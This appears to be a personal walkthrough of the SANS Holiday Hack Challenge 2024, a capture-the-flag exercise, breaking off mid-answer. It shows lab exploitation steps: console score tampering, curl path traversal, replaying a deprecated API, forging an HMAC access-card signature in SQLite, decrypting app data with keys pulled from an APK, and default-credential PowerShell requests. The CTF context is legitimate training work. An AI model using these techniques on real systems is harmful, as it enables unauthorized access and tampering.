# Holiday Hack Challenge 2024: Snow-maggedon

Report for Holiday Hack 2024: Snow-maggedon, this should be fun.

![fun](https://github.com/user-attachments/assets/99878f26-f441-4ef5-a694-6f7b2eceb517)

## Prologue

Prologue has three elves to interact with, Jingle, Angel, and Poinsettia.

### First Terminal - Jingle Ringford

This is our first terminal to get us used to interacting with them.

![image](https://github.com/user-attachments/assets/8c8b295e-8220-4118-8f88-79ebca8e3a68)

Just type 'answer' in the top box and press return.

![image](https://github.com/user-attachments/assets/b59cf0e6-d872-41aa-9191-68b89e07efe0)

### Elf Connect - Angle Candysalt

The next terminal is Elf Connect with Angle Candysalt.

![image](https://github.com/user-attachments/assets/daf217c5-1263-426a-9322-e314e455f632)

It is a game, the goal of the game is to group together similar items, for Gold you will have to get a high score. First for the groupings.

#### Round 1

`Comet 		                Vixen			Prancer		Blitzen` - Santa’s Reindeer.

`Belafonte	                Jingle Bells		Crosby		White Christmas` - Musicians and songs.

`Tinsel		                Garland			Star		Lights` - Christmas Tree related items.

`Mittens		        Gifts			Bag		Sleigh` - Christmas stuff, your Bag needs Gifts and you need Mittens to ride a Sleigh.

#### Round 2

`Metasploit	                Cobalt Strike	        HAVOC		Empire` - Penetration testing frameworks.

`Firda		                Cycript			AppMon		apktool` - Mobile App Testing.

`burp		                OWASP Zap		Nikto		wfuzz` - Application Testing.

`Nmap		                WireSHark		Nessus		netcat` - Network Tools.

#### Round 3

`WEP			        WPA2			TKIP		LEAP` - Wireless Encryption

`AES			        RSA			Blowfish	3DES` - Encryption Algorithms

`Caesar		                One-time pad	        Ottendorf	Scytale` - Cipher Techniques

`Symmetric	                Hybrid			Assemtric	hash` - Cryptography

#### Round 4

`TLS			        SSL			IPSEC		SSH` - Network Encryption

`http		                ftp			smtp		dns` - Layer 7 Protocols

`ethernet	                ppp			ieee 802.11	arp` - Layer 2 Protocols

`igmp		                ipx			icmp		ip` - Layer 3 Protocols

#### Elf Connect - GOLD

For Gold you need a high score, this is stored as a variable called score. You can just set it.

Right click in the frame with the game and select 'Inspect'.

![image](https://github.com/user-attachments/assets/9008bb32-8923-47e8-ab95-707f96cff954)

Go to sources for hhc24-elfconnect.holidayhackchallenge.com, and then to the challenge to view where it is initialized.

![image](https://github.com/user-attachments/assets/e3d40b10-01b7-4752-a150-742652fb5af2)

To increase the score go to 'Console' and type `score = 60000`, after your next move your score will update.

![image](https://github.com/user-attachments/assets/c2618d84-4495-4393-9f3f-6754867e5e03)

Ta-Da!

![image](https://github.com/user-attachments/assets/b378f9b8-3e66-4bc6-80e6-320cc8e47ec4)


### Elf Minder 9000 - Poinsettia McMittens

There is 12 levels to complete for Silver, and an additional one call 'A Real Pickel' that will reveal itself for gold. The first 12 levels can be completed without changing the game in anyway. It is key to note that clicking on a path will rotate it.

#### Sandy Start
![image](https://github.com/user-attachments/assets/35ee9ce4-bfdb-4d91-bf8f-926122c210d5)

#### Waves and Crates
![image](https://github.com/user-attachments/assets/939d2dd6-8900-493f-bdeb-2df5063b6f08)

#### Tidal Treasures
![image](https://github.com/user-attachments/assets/955ce315-5bbd-41f4-ad04-e0efa331fc77)

#### Dune Dash
![image](https://github.com/user-attachments/assets/1ea4d1dc-3291-4577-af96-557b7317c5ee)

#### Coral Cove
![image](https://github.com/user-attachments/assets/87d97832-c86d-4437-ae15-fcaf8b0a6607)

#### Shell Seekers
![image](https://github.com/user-attachments/assets/5ec16fa2-843d-4f7b-b28c-a625e49e2a8a)

#### Palm Grove Shuffle
![image](https://github.com/user-attachments/assets/b84edd72-5808-499c-ad2b-20f51e39c09a)

#### Tropical Triangle
![image](https://github.com/user-attachments/assets/a0f57592-54a9-4729-9a26-d1d7c6f6514f)

#### Crate Caper
![image](https://github.com/user-attachments/assets/5e4f903f-d24b-4373-8ef4-032de2e80121)

#### Shoreline Shuffle
![image](https://github.com/user-attachments/assets/3b11ab55-d37e-4f31-b20c-cec31e6654c0)

#### Beachy Bounty
![image](https://github.com/user-attachments/assets/6a3de1b3-1a4a-4f1f-ae6c-9363bc4c58e0)

#### Driftwood Dunes
![image](https://github.com/user-attachments/assets/6cf5f72c-34f1-4c93-a54e-961c0ea96bd6)

#### A Real Pickle - GOLD
This was my board for 'A Real Pickle', but not how I won.

![image](https://github.com/user-attachments/assets/22349e9a-fc91-405d-9206-188781103c66)

There is a few items that you could pursue in getting Gold. 
* First in the console you will notice the game is running from game2.js, there is game.js you can poke around in.
* There is an editor mode that can be enabled, I did use this but it was not required when I was done. To enable the admin mode, you can see that it is under `<div class="admin-controls hidden"></div>`. Just remove hidden.

![image](https://github.com/user-attachments/assets/0861efd4-12c8-497e-a65f-c29eea90da1f)

* I solved it by making my own level by hand and by noticing that you can make the Elf bounce around like crazy depending where you place the spring.

In FireFox -> Inspect -> Storage -> Local Storage -> hhc24-elfminder.holidayhackchallenge.com

![image](https://github.com/user-attachments/assets/5293cea3-cc5e-47fc-a887-b42d4c83a4ec)

`{"segments":[[[1,1],[2,1]],[[9,1],[9,2]],[[9,2],[9,3]],[[1,7],[2,7]],[[2,7],[3,7]],[[3,7],[4,7]],[[4,7],[5,7]],[[5,7],[5,6]],[[5,6],[5,5]],[[5,5],[5,4]],[[5,4],[5,3]],[[7,7],[8,7]],[[8,7],[9,7]],[[9,7],[10,7]],[[6,7],[7,7]],[[11,8],[11,9]]],"entities":[[10,7,7],[9,7,7],[9,3,6],[1,7,6],[2,1,7]]}`

If you are looking in the source for game2.js you will find the section about the edit mode. Right under that is an asset list.

![image](https://github.com/user-attachments/assets/adfde2e0-beb5-4550-9ac0-41ae83bb62b4)

What initially I had a problem with is the coordinates of the items on the map. What is not immediate is that the blocks are not simple 1,2,3,4.... Each block has multiple digits / locations that you can place an asset. The left edge, middle and right edge!

Now I can make what ever I want appear where ever I want it.

While messing with the assets I noticed that springs in the right locations make things go bonkers. Here is my map with my custom changes.
![image](https://github.com/user-attachments/assets/284a14f5-fd50-478e-acfb-8e9ceb6c0977)

You can influence the bonkers by flipping the paths and if you do it just right you get the Elf to Jump down and right to the flag.

![Hitchhikers-Guide-to-the-Galaxy-The-Answer-is-42](https://github.com/user-attachments/assets/83d9c98f-b34f-4035-8bd6-5711b823d082)

My winning winning game board.

![image](https://github.com/user-attachments/assets/1873f4d8-3295-43a0-8cf5-bd71fb256ac0)


## Act 1

Act 1 has three challenges with Bow, Morcel, and Jewell.

### cURLing - Bow Ninecandle

cURLing is going to be fun, if you get lost ask your favorite AI.

#### cURLing 1
Unlike the defined standards of a curling sheet, embedded devices often have web servers on non-standard ports.  Use curl to retrieve the web page on host "curlingfun" port 8080.
If you need help, run the 'hint' command.

`curl http://curlingfun:8080`

![image](https://github.com/user-attachments/assets/d1d4519f-13cd-4137-b19e-d45dc301f757)


#### cURLing 2
Embedded devices often use self-signed certificates, where your browser will not trust the certificate presented.  Use curl to retrieve the TLS-protected web page at https://curlingfun:9090/

`curl -k https://curlingfun:9090`

We need -k for insecure, so it works with a self signed cert.

![image](https://github.com/user-attachments/assets/0f4317ba-c878-4882-960a-dca42f278749)


#### cURLing 3 A
Working with APIs and embedded devices often requires making HTTP POST requests. Use curl to send a request to https://curlingfun:9090/ with the parameter "skip" set to the value "alabaster", declaring Alabaster as the team captain.

`curl -k "https://curlingfun:9090/?skip=alabaster"`

Just like we would with a url ?skip=alabaster works.

![image](https://github.com/user-attachments/assets/4b7ff340-a7de-47d0-8527-b0ee6a700517)

#### cURLing 3 B
Working with APIs and embedded devices often requires making HTTP POST requests. Use curl to send a request to https://curlingfun:9090/ with the parameter "skip" set to the value "alabaster", declaring Alabaster as the team captain.

`curl -k https://curlingfun:9090/ --data "skip=alabaster"`

Post data is a little more work but it is the same idea. Add --data and skip=alabaster.

![image](https://github.com/user-attachments/assets/cdd98902-0d3f-4028-803b-fd9fd158c554)

#### cURLing 4
Working with APIs and embedded devices often requires maintaining session state by passing a cookie.  Use curl to send a request to https://curlingfun:9090/ with a cookie called "end" with the value "3", indicating we're on the third end of the curling match.

`curl -k -b "end=3" https://curlingfun:9090/`

A cookie requires -b "end=3"

![image](https://github.com/user-attachments/assets/96886b9f-ad93-460f-84bc-ad1cdd318e5e)

#### cURLing 5
Working with APIs and embedded devices sometimes requires working with raw HTTP headers.  Use curl to view the HTTP headers returned by a request to https://curlingfun:9090/

`curl -k -I https://curlingfun:9090/`

-I will get the HEAD only for us.

![image](https://github.com/user-attachments/assets/40a233df-b3ce-4418-acb3-bc61f78b4521)

#### cURLing 6
Working with APIs and embedded devices sometimes requires working with custom HTTP headers.  Use curl to send a request to https://curlingfun:9090/ with an HTTP header called "Stone" and the value "Granite".

`curl -k -H "Stone: Granite" https://curlingfun:9090/`

![image](https://github.com/user-attachments/assets/e1744264-cf00-4138-8af1-9d914c012aa4)

#### cURLing 7
curl will modify your URL unless you tell it not to.  For example, use curl to retrieve the following URL containing special characters: https://curlingfun:9090/../../etc/hacks

`curl --path-as-is -k "https://curlingfun:9090/../../etc/hacks"`

--path-as-is is the flag we need.

![image](https://github.com/user-attachments/assets/1a8b23ab-347a-4943-b434-c6f099e5d087)

#### cURLing GOLD
Bow Ninecandle will challenge you to complete this in just three commands.

`curl -X POST https://curlingfun:9090/ -d "skip=bow" -H "Cookie: end=10" -H "Hack: 12ft"`

`curl --path-as-is -k "https://curlingfun:9090/../../etc/button"`

`curl -k -L https://curlingfun:9090/GoodSportsmanship`

![image](https://github.com/user-attachments/assets/3bf8098d-b090-4dba-b395-5a4cb1e52ab0)


### Frosty Keypad - Morcel Nougat
The first thing we need to complete Frosty Keypad is the two items that Morcel is talking about.

First is the Frost Book. Which is here, well it would be if I hadn't picked it up already.

![image](https://github.com/user-attachments/assets/5ffe317d-1d7d-486b-80b5-c3bd2b90657b)

Next is the UV flash light.

![image](https://github.com/user-attachments/assets/dc7c6e55-da8a-4bb3-8ebd-bcdd724fe013)

Once you open the Frost Keypad there is a sticky note with some codes and the pad.

![image](https://github.com/user-attachments/assets/83d01d67-43d1-4029-802f-19ae771c8e5f)

#### Code 1
The codes are.
2:6:1
4:19:3
6:1:1
3:10:4
14:8:3

These are like older copy protection schemes. It is in the following format.

`PAGE:WORD:LETTER`

`So Page 2, Word 6 (SNUG), Letter 1 (S)`

When we finish we spell SANTA.

Now with the flash light we can see what keys they are using.

![image](https://github.com/user-attachments/assets/95494f8a-c412-484e-b42f-59f61137eb86)

The keys in use are 2,6,7,8. Using an a phone keypad we spell SANTA. The other hint is it sounds like a phone when you press the buttons.

![image](https://github.com/user-attachments/assets/809c7393-38a9-4d1b-89db-1d0bf73ad435)

`72682`

![image](https://github.com/user-attachments/assets/0a64aff9-056c-4f7f-9106-1cb82d736e34)

#### Slices
The next thing we need to do is download the heuristic_edge_detection.py and the slices so we can complete our hint for Hardware Part 1. I downloaded the slices and put them into slices with the py script next to them and the output will be an image!

![image](https://github.com/user-attachments/assets/1582cfb1-cc0c-47b2-a43b-5a1b304157ef)

`https://gist.githubusercontent.com/arnydo/5dc85343eca9b8eb98a0f157b9d4d719/raw/78aa80e7fcead23fdd7f890b466a5f00ad956b7d/heuristic_edge_detection.py`

![image](https://github.com/user-attachments/assets/d5dbac44-e773-4bac-ae9a-ab304280ba58)

Just need to flip it around and there is some communication settings for us.

![image](https://github.com/user-attachments/assets/b8f51979-adce-44ef-987e-efccd21ed023)

#### Code 2
There is one more code tucked away in there, I was going to brute force it but as I was playing with it I guess it correctly. Never underestimate an idiot with a keyboard. Too bad I was going to get chatgtp to do it for me.

![I think](https://github.com/user-attachments/assets/afda6d15-80c8-49f2-99c6-4cd56b2857d4)

`22786`

![image](https://github.com/user-attachments/assets/45d9e210-1102-4105-b88b-993c10576abe)


### Hardware - Jewel Loggins
This is a two parter, first we need to get the NP2103 UART-BRIDGE connected. The good news is we have the needed settings from FROSTY KEYBOARD to do this.

#### Hardware Part 1

This process is pretty easy but there is one thing to worry about while connecting the cables.
```
G -> G
T -> R
R -> T
V -> V
```

You need to make sure RxT, so other wise R will go to and T will transmit to T and it wont work. Also the Voltage is 3, from the manual.

![image](https://github.com/user-attachments/assets/adb4ca92-a88a-41a2-b621-6a52a5aca614)

##### Hardware Part 1 GOLD
Back to right click -> Inspect in main.js.

```
// Build the URL with the request ID as a query parameter
// Word on the wire is that some resourceful elves managed to brute-force their way in through the v1 API.
// We have since updated the API to v2 and v1 "should" be removed by now.
// const url = new URL(`${window.location.protocol}//${window.location.hostname}:${window.location.port}/api/v1/complete`);
const url = new URL(`${window.location.protocol}//${window.location.hostname}:${window.location.port}/api/v2/complete`); 
```

V1 sounds like what we want to do, we have already completed this. I wonder if we replay our silver solution to the v1 if that will give us GOLD.

```
POST https://hhc24-hardwarehacking.holidayhackchallenge.com/api/v1/complete
{"requestID":"53f33715-5f9a-4ea4-8cab-3e575ad74898","serial":[3,9,2,2,0,3],"voltage":3}
```

Yup that works.

![image](https://github.com/user-attachments/assets/cf6f46ae-3583-457b-afd3-db5eaf53e6cc)

#### Hardware Part 2
We now need to grant access to card 42. Start the terminal up and go to the default setting.

![image](https://github.com/user-attachments/assets/deaa6577-8f44-4519-a429-f5183bc6af4e)

Going up through the command history gives us what we need to do.

![image](https://github.com/user-attachments/assets/2d9f7e90-bb60-4cbe-a225-d9939117f0f0)

##### Hardware Part 2 GOLD
We have an SQLie 3 db in the directory with us.

![image](https://github.com/user-attachments/assets/0f2ea492-3ad5-4f76-84b4-55465470dec1)

```
sqlite3   
SQLite version 3.40.1 2022-12-28 14:03:47
Enter ".help" for usage hints.
Connected to a transient in-memory database.
Use ".open FILENAME" to reopen on a persistent database.
sqlite> .open access_cards
sqlite> .tables
access_cards  config      
sqlite> select * from config
   ...> ;
1|hmac_secret|9ed1515819dec61fd361d5fdabb57f41ecce1a5fe1fe263b98c0d6943b9b232e
2|hmac_message_format|{access}{uuid}
3|admin_password|3a40ae3f3fd57b2a4513cca783609589dbe51ce5e69739a33141c5717c20c9c1
4|app_version|1.0
sqlite> 

sqlite> .schema access_cards
CREATE TABLE access_cards (
            id INTEGER PRIMARY KEY,
            uuid TEXT,
            access INTEGER,
            sig TEXT
        );
```

Well we know its hmac, cyberchef can help.

`2|hmac_message_format|{access}{uuid} ?`

The HMAC secret is our key, UTF8 with SHA256. I guessed at the format, I started with SHA :)

The next part we need is the access we want plus the UUID.

We need to drop a 1 in front of the UUID of card 42.

```
sqlite> select * from access_cards where id = '42';
42|c06018b6-5e80-4395-ab71-ae5124560189|0|ecb9de15a057305e5887502d46d434c9394f5ed7ef1a51d2930ad786b02f6ffd
```

Plus our secret is:

`1c06018b6-5e80-4395-ab71-ae5124560189`

![image](https://github.com/user-attachments/assets/0c438b94-751d-43e7-b92e-ae470dbb7dcb)

`UPDATE access_cards SET access = 1, sig = '135a32d5026c5628b1753e6c67015c0f04e26051ef7391c2552de2816b1b7096' where id = 42;`

![image](https://github.com/user-attachments/assets/8b80ff89-8e21-4104-8a4d-9d04318124cf)

## Act 2
Our next challenges will be with Piney, Chimney, and EVE. They are also starting to get more challenging.

### Mobile Analysis - Eve Snowshoes
We need to find the name missing from the debug (apk) and the release (aab) version of the mobile application.

#### Mobile Debug APK
First we can download SantaSwipe.apk to our machine, we are going to need some mobile tools like 

`wget https://www.holidayhackchallenge.com/2024/SantaSwipe.apk`

There is a few ways to do this, but I went with a direct approach.

We can open the apk directly with zip.

```
cp SantaSwipe.apk SantaSwipe.zip
unzip SantaSwipe.zip
```
The file we need to look at is the classes3.dex, we can do a really simple solution and just do a strings on it.

```
strings classes3.dex | grep -i select
SELECT Item FROM NaughtyList
SELECT Item FROM NiceList
9SELECT Item FROM NormalList WHERE Item NOT LIKE '%Ellie%'
```

![image](https://github.com/user-attachments/assets/250169e0-1bda-4579-bef8-9d3d09e1034b)

If we want to be really complicated we can run the APK and do a manually.

If you go to `https://appetize.io/` you can run the apk in a test environment, we just need to get it to install which is going to take a little work. Also we need to work fast we get a whole 180 seconds to do this.

First pick an Android device from the list and we are going to want to enable the 'ADB Tunnel' so that will need to be installed on your system.

`sudo apt-get install adb`

Once ADB is install we can start the demo Android device.

![image](https://github.com/user-attachments/assets/5e28f9bf-c66a-42bf-ac54-ac7c39530f8c)

Once the device is started under the ADB Tunnel tab there will be an ssh connection for us.

![image](https://github.com/user-attachments/assets/04fe8bb6-fdf2-4430-9cfa-974dacfebaa9)

We are going to run that, then connect adb to it and then use adb to install the application.

```
ssh -fN -o StrictHostKeyChecking=no -oHostKeyAlgorithms=+ssh-rsa -p 2210 g2lfthywfzs5pvbtnpsejyydna@ams-android-14.appetize.io -L6000:localhost:5623 && adb connect localhost:6000
adb install SantaSwipe.apk
```

![image](https://github.com/user-attachments/assets/fde3e863-956b-46ad-b246-562c9f886136)

![image](https://github.com/user-attachments/assets/724c5ae9-2901-4e82-8d0a-f507f683761e)

With the application running we need something to compare it to, we can use `d2j-dex2jar` to turn the dex file into a jar file so we can open it up with JD-GUI.

![image](https://github.com/user-attachments/assets/8ea7e415-d6a4-4f06-9e7e-4e503ef622ea)

It is Ellie from Alabama USA.

#### Mobile Debug AAB - GOLD

The AAB file is different, we cannot use the same approach. AAB is an Android App Bundle, a AAB is not directly installable like an APK. So what we used for the APK will not work directly on the AAB file.

But we wont let that stop us, while we cannot work on the AAB directly what if we just converted it to an APK.

We need Bundle tool from Google. `https://developer.android.com/studio/command-line/bundletool`

`java -jar bundletool.jar build-apks --bundle=SantaSwipeSecure.aab --output=my.apks --mode=universal`

The output my.apks is just another zip file we can open.

```
mv my.apks my.zip
unzip my.zip
```

Then we can do the same thing with the APK we did before.

```
mv universal.apk universal.zip
unzip universal.zip
```

Then back to the dex files, we will need to convert them again to jar. But this time we just need classes.dex.

`d2j-dex2jar classes.dex`

Then find the DatabaseHelper.class.

![image](https://github.com/user-attachments/assets/bcd16fe0-8086-4d0f-adba-f15bfb7aceac)

Womp, Womp. It looks encoded or encrypted. It will not base64 decode into anything of use so it must be encryption.

![image](https://github.com/user-attachments/assets/de934232-5d42-46bb-9fe5-9aaf66d46cb1)

Then just above where we saw what looks like the db.

![image](https://github.com/user-attachments/assets/8ee14580-4d8b-4a18-8bb0-d86f239da6b4)

We are going to need an `IV` and `Secret Key`. I bet they are in `resources.arsc`, we just need access to that. Use `apktool d universal.apk` on our previous file. I guess we should have done this first but now we learned something new.

We want ek and iv.

![image](https://github.com/user-attachments/assets/652618a5-dc85-4609-97fc-b524840e492b)

Depending on your path you are looking for `/universal/res/values/strings.xml`.

![image](https://github.com/user-attachments/assets/8240f72b-0438-4b9b-bc7c-b4811b2cf41c)

```
<string name="ek">rmDJ1wJ7ZtKy3lkLs6X9bZ2Jvpt6jL6YWiDsXtgjkXw=</string>
<string name="iv">Q2hlY2tNYXRlcml4</string>
```

Now we can get ChatGPT to do the work for us. I will cut out the long list of names to decrypt.

![image](https://github.com/user-attachments/assets/2d427821-a899-4024-9ffe-15bccae156e7)


```
import base64
from Crypto.Cipher import AES

# Example: The provided encryption key (Base64 encoded)
ek = base64.b64decode("rmDJ1wJ7ZtKy3lkLs6X9bZ2Jvpt6jL6YWiDsXtgjkXw=")

# Base64 encoded IV string (replace with the actual IV)
iv_base64 = "Q2hlY2tNYXRlcml4"  # replace with actual Base64 IV

# Decode the Base64 encoded IV
iv = base64.b64decode(iv_base64)

# Ensure the IV is exactly 12 bytes for AES/GCM (standard for GCM mode)
if len(iv) != 12:
    raise ValueError("The IV must be 12 bytes long for AES/GCM.")

# Array of Base64 encoded ciphertexts (replace with your actual ciphertexts)
ciphertexts_base64 = [
        "L2HD1a45w7EtSN41J7kx/hRgPwR8lDBg9qUicgz1qhRgSg==", "IWna1u1qu/4LUNVrbpd8riZ+w9oZNN1sPRS2ujQpMqAAt114Yw==", "MWfO0+M1t5IvQtN2ad9w3hp81sYQIIaX6veq03bnk6I4H/1n89gW", "LmHJ164506skXdh3K9MZ/BBiw90TRO2mD0Hp9Nuoxu4ghx5/WQ==", "J2XF2645xKciX9RgK9MR+wZ60NIbKIsOTRSHP0jkBJPaF0djlqbc", "LGfJ0q451qslWt14aZd8rjtr1ZMtJItIvrKk8RRQWh2U6bQSEdPga59XDQ==", "LWTBzOt4u/4KXt99aJ18riBgy8cSJcpvtrKnM4IEsMDr9AwtlSJW+S/jdoHvXA==", "I2HM3+w1t4opQ953c5x8rjZvzNITIEFFaMC3bP4bW/FptwSEIzo=", "K3vJ2Od1+79qEeN2apZ8rjx6w98OKXRQNvvj/tYXj2mFoDhaZw==", "O33D06452K0nWtA1J7kx/hRgtZNzI71BDpxorJ6mxImw/A==",

, "J2zf2/B95PJmf9RuJ7k1/AZr259XFLll5xvRfxu/YDOTFR460RwK+Q=="
]

# Function to decrypt each ciphertext
def decrypt_ciphertexts(ciphertexts_base64):
    for ciphertext_base64 in ciphertexts_base64:
        # Base64 decode the ciphertext and tag
        ciphertext_with_tag = base64.b64decode(ciphertext_base64)
        
        # Split the ciphertext and tag (assuming the last 16 bytes are the tag)
        ciphertext = ciphertext_with_tag[:-16]  # Ciphertext without tag
        tag = ciphertext_with_tag[-16:]  # Last 16 bytes as tag

        # Initialize the cipher in AES/GCM mode
        cipher = AES.new(ek, AES.MODE_GCM, nonce=iv)

        try:
            # Decrypt and authenticate
            plaintext = cipher.decrypt_and_verify(ciphertext, tag)
            print(f"Decrypted text: {plaintext.decode('utf-8')}")
        except ValueError as e:
            print(f"Decryption failed: {str(e)}")

# Decrypt the array of ciphertexts
decrypt_ciphertexts(ciphertexts_base64)
```

We could do this smarter, but we can just look at the lists. Run the app just like the previous one and just go down the lists.

![image](https://github.com/user-attachments/assets/d2f92987-c4b6-4f58-93a7-fcd1be36a1b1)

`Decrypted text: Joshua, Birmingham, United Kingdom`

### Snowball Showdown - Dusty Giftwrap
This is a similar challenge to the previous years with the snowball fights, we are going to be changing client side variables.

#### Single Player
If you look at the end of the URL we can see single player is false in a private room, there is a good place to start. Who wants to play with other people ew.

`&singlePlayer=false`

#### Silver

There is many settings we can change for Silver, but I choose `game.scene.scenes[0].snowBallBlastRadius = 100000`. Using that we can blast right through the barrier and just toss them at his face until we win.

![image](https://github.com/user-attachments/assets/f204adb9-3012-4418-be3d-4a7586e5ed43)

Done.

#### GOLD
There is a hint about a weapon that was misplace that can win with a single blow. We just need to find it.

Digging around on the page there is assets talking about an airplane, and a MOASB. Which is a play on a real device, the [MOAB](https://en.wikipedia.org/wiki/GBU-43/B_MOAB) mother of all bombs so I guess this is the mother of all snowballs? 

See I didn't waste my youth playing video games it's paying back!

Again never under estimate an idiot in front of a keyboard, I found a ws looking at items for Wombley. That would not be there for no reason lets poke at that.

![image](https://github.com/user-attachments/assets/5452d6b1-f7d9-46ab-ac32-96cf67488b81)

After a few attempts we got it.

![image](https://github.com/user-attachments/assets/b0092778-4bee-46ec-be26-703dd6f2b897)

##### THE MOASB

`game.scene.scenes[0].ws.sendMessage({ type: 'moasb'})`

![image](https://github.com/user-attachments/assets/ccd251e6-ddb6-430a-b197-f39aa7bd3ee3)

### PowerShell MFA Challenge
This should be strait forward.

#### Question 1
1) There is a file in the current directory called 'welcome.txt'. Read the contents of this file

`type welcome.txt`

#### Question 2
2) Geez that sounds ominous, I'm sure we can get past the defense mechanisms. 
We should warm up our PowerShell skills. 
How many words are there in the file?

```
(Get-Content "welcome.txt" | Measure-Object -Word).Words
180
```

#### Question 3
3) There is a server listening for incoming connections on this machine, that must be the weapons terminal. What port is it listening on?

`netstat -an` 

#### Question 4
4) You should enumerate that webserver. Communicate with the server using HTTP, what status code do you get?

```
Invoke-WebRequest -Uri 127.0.0.1:1225
Invoke-WebRequest: Response status code does not indicate success: 401 (UNAUTHORIZED).
```

#### Question 5
5) It looks like defensive measures are in place, it is protected by basic authentication. 
Try authenticating with a standard admin username and password.

`Invoke-WebRequest -Uri "http://127.0.0.1:1225" -AllowUnencryptedAuth -Credential (New-Object System.Management.Automation.PSCredential("admin", (ConvertTo-SecureString "admin" -AsPlainText -Force)))`

#### Question 6
6) There are too many endpoints here. 
Use a loop to download the contents of each page. What page has 138 words? 
When you find it, communicate with the URL and print the contents to the terminal.

```
$counter = 1

while ($counter -le 50) {
    # Fetch content from the endpoint
    $content = (Invoke-WebRequest -Uri "http://127.0.0.1:1225/endpoints/$counter" -AllowUnencryptedAuth -Credential (New-Object System.Management.Automation.PSCredential("admin", (ConvertTo-SecureString "admin" -AsPlainText -Force)))).Content
    
    # Count words in the content
    $wordCount = $content.Split() | Measure-Object -Word
    $words = $wordCount.Words

    # Check if the word count is 138
    if ($words -eq 138) {
        Write-Host "Found 138 words at endpoint/$counter"
        break
    }

    # Increment counter
    $counter++
}
```

Thanks ChatGTP

`Found 138 words at endpoint/13`

`(Invoke-WebRequest -Uri "http://127.0.0.1:1225/endpoints/13" -AllowUnencryptedAuth -Credential (New-Object System.Management.Automation.PSCredential("admin", (ConvertTo-SecureString "admin" -AsPlainText -Force)))).Content`


#### Question 7
7) There seems to be a csv file in the comments of that page. 
 That could be valuable, read the contents of that csv-file!

`(Invoke-WebRequest -Uri "http://127.0.0.1:1225/token_overview.csv" -AllowUnencryptedAuth -Credential (New-Object System.Management.Automation.PSCredential("admin", (ConvertTo-SecureString "admin" -AsPlainText -Force)))).Content `

```
 file_MD5hash,Sha256(file_MD5hash)                      
04886164e5140175bafe599b7f1cacc8,REDACTED
664f52463ef97bcd1729d6de1028e41e,REDACTED
3e03cd0f3d335c6fb50122553f63ef78,REDACTED                  
f2aeb18f5b3f08420eed9b548b6058c3,REDACTED
32b9401a6d972f8c1a98de145629ea9d,REDACTED
3a79238df0a92ab0afa44a85f914fc3b,REDACTED
49c2a68b21b9982aa9fd64cf0fd79f72,REDACTED
f8142c1304efb9b7e9a7f57363c2d286,REDACTED
706457f6dd78729a8bed5bae1efaeb50,REDACTED
bb0564aa5785045937a35a9fa3fbbc73,REDACTED
4173a7bc22aee35c5fc48261b041d064,REDACTED
198b8bf2cd30a7c7fed464cca1720a88,REDACTED
3a7c8ecffeeadb164c31559f8f24a1e7,REDACTED
288e60e318d9ad7d70d743a614442ffc,REDACTED
87ab4cb29649807fdb716ac85cf560ea,REDACTED
89f3ec1275407c9526a645602d56e799,REDACTED
33539252b40b5c244b09aee8a57adbc9,REDACTED
152899789a191d9e9150a1e3a5513b7f,REDACTED
7cd48566f118a02f300cdfa75dee7863,REDACTED
d798a55fca64118cea2df3c120f67569,REDACTED
6ef5570cd43a3ec9f43c57f662201e55,REDACTED
bf189d47c3175ada98af398669e3cac3,REDACTED
743ac25389a0b430dd9f8e72b2ec9d7f,REDACTED
270aabd5feaaf40185f2effa9fa2cd6e,REDACTED
8b58850ee66bd2ab7dd2f5f850c855f8,REDACTED
6fd00cbda10079b1d55283a88680d075,REDACTED
612001dd92369a7750c763963bc327f0,REDACTED
010f2cc580f74521c86215b7374eead6,REDACTED
29860c67296d808bc6506175a8cbb422,REDACTED
7b7f6891b6b6ab46fe2e85651db8205f,REDACTED
45ffb41c4e458d08a8b08beeec2b4652,REDACTED
d0e6bfb6a4e6531a0c71225f0a3d908d,REDACTED
bd7efda0cb3c6d15dd896755003c635c,REDACTED
5be8911ced448dbb6f0bd5a24cc36935,REDACTED
1acbfea6a2dad66eb074b17459f8c5b6,REDACTED
0f262d0003bd696550744fd43cd5b520,REDACTED
8cac896f624576d825564bb30c7250eb,REDACTED
8ef6d2e12a58d7ec521a56f25e624b80,REDACTED
b4959370a4c484c10a1ecc53b1b56a7d,REDACTED
38bdd7748a70529e9beb04b95c09195d,REDACTED
8d4366f08c013f5c0c587b8508b48b15,REDACTED
67566692ca644ddf9c1344415972fba8,REDACTED
8fbf4152f89b7e309e89b9f7080c7230,REDACTED
936f4db24a290032c954073b3913f444,REDACTED
c44d8d6b03dcd4b6bf7cb53db4afdca6,REDACTED
cb722d0b55805cd6feffc22a9f68177d,REDACTED
724d494386f8ef9141da991926b14f9b,REDACTED
67c7aef0d5d3e97ad2488babd2f4c749,REDACTED
5f8dd236f862f4507835b0e418907ffc,4216B4FAF4391EE4D3E0EC53A372B2F24876ED5D124FE08E227F84D687A7E06C

# [*] SYSTEMLOG
# [*] Defence mechanisms activated, REDACTING endpoints, starting with sensitive endpoints
# [-] ERROR, memory corruption, not all endpoints have been REDACTED
# [*] Verification endpoint still active
# [*] http://127.0.0.1:1225/tokens/<sha256sum>
# [*] Contact system administrator to unlock panic mode
# [*] Site functionality at minimum to keep weapons active
```

#### Question 8
8) Luckily the defense mechanisms were faulty! 
There seems to be one api-endpoint that still isn't redacted! Communicate with that endpoint!

```
PS /home/user> (Invoke-WebRequest -Uri "http://127.0.0.1:1225/tokens/4216B4FAF4391EE4D3E0EC53A372B2F24876ED5D124FE08E227F84D687A7E06C" -AllowUnencryptedAuth -Credential (New-Object System.Management.Automation.PSCredential("admin", (ConvertTo-SecureString "admin" -AsPlainText -Force)))).Content
<h1>[!] ERROR: Missing Cookie 'token'</h1>          
```

#### Question 9
9) It looks like it requires a cookie token, set the cookie and try again.

```
PS /home/user> (Invoke-WebRequest -Uri "http://127.0.0.1:1225/tokens/4216B4FAF4391EE4D3E0EC53A372B2F24876ED5D124FE08E227F84D687A7E06C" -AllowUnencryptedAuth -Headers @{ "Cookie" = "token=5f8dd236f862f4507835b0e418907ffc" } -Credential (New-Object System.Management.Automation.PSCredential("admin", (ConvertTo-SecureString "admin" -AsPlainText -Force)))).Content

<h1>Cookie 'mfa_code', use it at <a href='1735442580.4867175'>/mfa_validate/4216B4FAF4391EE4D3E0EC53A372B2F24876ED5D124FE08E227F84D687A7E06C</a></h1>
```

#### Question 10
10) Sweet we got a MFA token! We might be able to get access to the system.
 Validate that token at the endpoint!

```
